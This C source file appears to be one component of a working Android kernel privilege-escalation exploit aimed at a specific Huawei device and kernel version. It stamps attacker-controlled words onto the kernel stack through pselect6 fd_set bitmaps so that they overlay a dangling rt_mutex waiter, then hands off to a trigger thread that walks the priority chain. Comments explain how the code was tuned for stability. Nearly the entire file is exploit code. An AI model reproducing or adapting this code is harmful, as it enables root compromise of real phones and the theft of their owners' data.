/*
 * stack stamper
 * WLZ-AN00 (nova 6 5G / Kirin 990, Huawei 5.10.43)
 */
#define _GNU_SOURCE

#include <errno.h>
#include <fcntl.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>
#include <sys/resource.h>
#include <sys/select.h>
#include <sys/syscall.h>

#include "utils.h"
#include "exp64/payload.h"

#ifndef pr_debug
#define pr_debug(fmt, ...) ((void)0)
#endif

extern atomic_int g_consumer_go;
extern atomic_int g_stamp_failed;

/* FDS_BYTES(320) = 40 bytes per bitmap; 6 * 40 = 240 <= sizeof(stack_fds) */
#define PSELECT_NFDS       320
#define PSELECT_SET_BYTES  40
/* fd_set byte offset that aliases rt_waiter byte 0 (see header comment) */
#define PSELECT_WAITER_OFF 0x30
/* controllable payload bytes: waiter+0x00 .. waiter+0x48 */
#define STAMP_PAYLOAD_LEN  0x48
/* fd numbers touched by the payload words (64..255) */
#define STAMP_FD_FIRST     64
#define STAMP_FD_LAST      255
#define STAMP_FD_COUNT     (STAMP_FD_LAST - STAMP_FD_FIRST + 1)
/* writers are parked above this fd so no dup2() below can close them */
#define STAMP_WR_FD_MIN    600
/* Park INSIDE do_select essentially forever: the trigger fires within the
 * first seconds, and staying blocked in the kernel keeps this thread's stack
 * (and the stamped rt_waiter) frozen at depth with ZERO CPU.  Returning to
 * userspace would force a spin loop to protect the invariant -- that spin is
 * what pegged a core at 100%.  ~3.5 years of timeout: nobody waits that
 * long, and any later teardown is a reboot. */
#define STAMP_PARK_SEC     100000000L

static int g_stamp_ready;

/*
 * stamp_fds_prepare — make every fd the payload can select() refer to an
 * empty pipe read end with a live writer.
 */
static int stamp_fds_prepare(void) {
    if (g_stamp_ready) {
        return 1;
    }

    struct rlimit rl;
    if (getrlimit(RLIMIT_NOFILE, &rl) == 0) {
        rlim_t want = 4096;
        if (rl.rlim_cur < want) {
            struct rlimit n = {want, want};
            setrlimit(RLIMIT_NOFILE, &n);
        }
    }

    /* ONE pipe, duplicated across the fd range.  The old version created 192
     * separate pipes, and the kernel charges pipe pages per-user: a few parked
     * children then blew past fs.pipe-user-pages-hard and F_SETPIPE_SZ started
     * failing with EPERM (which is what killed the pipe phys-r/w stage).  All
     * we need is "these fds are open and poll() reports nothing". */
    int p[2];
    if (pipe(p) != 0) {
        pr_warning("stamp_fds: pipe failed errno=%d\n", errno);
        return 0;
    }
    /* one page is plenty: the pipe is never read or written */
    fcntl(p[0], F_SETPIPE_SZ, 4096);

    int keep = fcntl(p[1], F_DUPFD, STAMP_WR_FD_MIN);
    close(p[1]);
    if (keep < STAMP_WR_FD_MIN) {
        pr_warning("stamp_fds: F_DUPFD failed errno=%d\n", errno);
        close(p[0]);
        return 0;
    }

    for (int i = 0; i < STAMP_FD_COUNT; i++) {
        int target = STAMP_FD_FIRST + i;
        if (dup2(p[0], target) < 0) {
            pr_warning("stamp_fds: dup2 %d->%d errno=%d\n", p[0], target, errno);
            if (p[0] < STAMP_FD_FIRST || p[0] > STAMP_FD_LAST) {
                close(p[0]);
            }
            return 0;
        }
    }
    if (p[0] < STAMP_FD_FIRST || p[0] > STAMP_FD_LAST) {
        close(p[0]);
    }

    g_stamp_ready = 1;
    pr_info("stamp_fds: single pipe read-end on fds %d..%d (writer fd %d)\n",
            STAMP_FD_FIRST, STAMP_FD_LAST, keep);
    return 1;
}

void do_stamp_stack(uint64_t *buf) {
    unsigned char wfds[PSELECT_SET_BYTES];
    unsigned char efds[PSELECT_SET_BYTES];
    struct timespec ts;

    if (!stamp_fds_prepare()) {
        /* The fd layout did not match, so the waiter fields were never
         * stamped.  Firing sched_setattr here would walk uninitialised
         * kernel-stack memory (the rt_mutex_adjust_prio_chain panic).
         * Fail this attempt instead: consumer checks g_stamp_failed and
         * skips the trigger, main still runs pi_cleanup_self(). */
        atomic_store(&g_stamp_failed, 1);
        return;
    }

    memset(wfds, 0, sizeof(wfds));
    memset(efds, 0, sizeof(efds));

    /*
     * word k of the payload must land on rt_waiter + 8*k.  The bitmaps are
     * contiguous: write set covers fd_set[0x28,0x50), except set [0x50,0x78).
     */
    memcpy(wfds + 8,  buf + 0, 8);   /* +0x00 tree_entry.__rb_parent_color */
    memcpy(wfds + 16, buf + 1, 8);   /* +0x08 tree_entry.rb_right          */
    memcpy(wfds + 24, buf + 2, 8);   /* +0x10 tree_entry.rb_left = target  */
    memcpy(wfds + 32, buf + 3, 8);   /* +0x18 pi_tree_entry.__rb_parent     */
    memcpy(efds + 0,  buf + 4, 8);   /* +0x20 pi_tree_entry.rb_right        */
    memcpy(efds + 8,  buf + 5, 8);   /* +0x28 pi_tree_entry.rb_left         */
    memcpy(efds + 16, buf + 6, 8);   /* +0x30 waiter->task                  */
    memcpy(efds + 24, buf + 7, 8);   /* +0x38 waiter->lock                  */
    memcpy(efds + 32, buf + 8, 8);   /* +0x40 waiter->prio (must != task)   */

    ts.tv_sec = STAMP_PARK_SEC;
    ts.tv_nsec = 0;

    pr_info("stamp: pselect6 nfds=%d waiter_off=%#x prio=%llu\n",
            PSELECT_NFDS, PSELECT_WAITER_OFF,
            (unsigned long long)buf[8]);

    /* Let the consumer fire only after the bitmaps have been copied in. */
    atomic_store(&g_consumer_go, 1);

    extern atomic_int g_consumer_done;
    for (;;) {
        syscall(__NR_pselect6, PSELECT_NFDS, NULL, wfds, efds, &ts, NULL);

        if (atomic_load_explicit(&g_consumer_done, memory_order_acquire))
            break;

        /*
         * Spurious wake (EINTR) before the chain walk consumed the waiter.
         * Running any syscall while pi_blocked_on still points at the
         * stamped waiter would reuse this stack frame and clobber the
         * payload; instead re-stamp the SAME bytes into fresh bitmaps and
         * re-park.  This replaces the old userspace yield-spin (which pegged
         * a core whenever pselect returned early).
         */
        memcpy(wfds + 8,  buf + 0, 8);
        memcpy(wfds + 16, buf + 1, 8);
        memcpy(wfds + 24, buf + 2, 8);
        memcpy(wfds + 32, buf + 3, 8);
        memcpy(efds + 0,  buf + 4, 8);
        memcpy(efds + 8,  buf + 5, 8);
        memcpy(efds + 16, buf + 6, 8);
        memcpy(efds + 24, buf + 7, 8);
        memcpy(efds + 32, buf + 8, 8);
    }

    /*
     * Chain consumed.  Return to the caller, which nulls the dangling
     * pi_blocked_on via a legitimate blocking PI-futex acquisition before
     * parking with zero CPU.  No syscall is issued here: the caller's cleanup
     * is what overwrites ->pi_blocked_on, so it is safe by construction.
     */
}
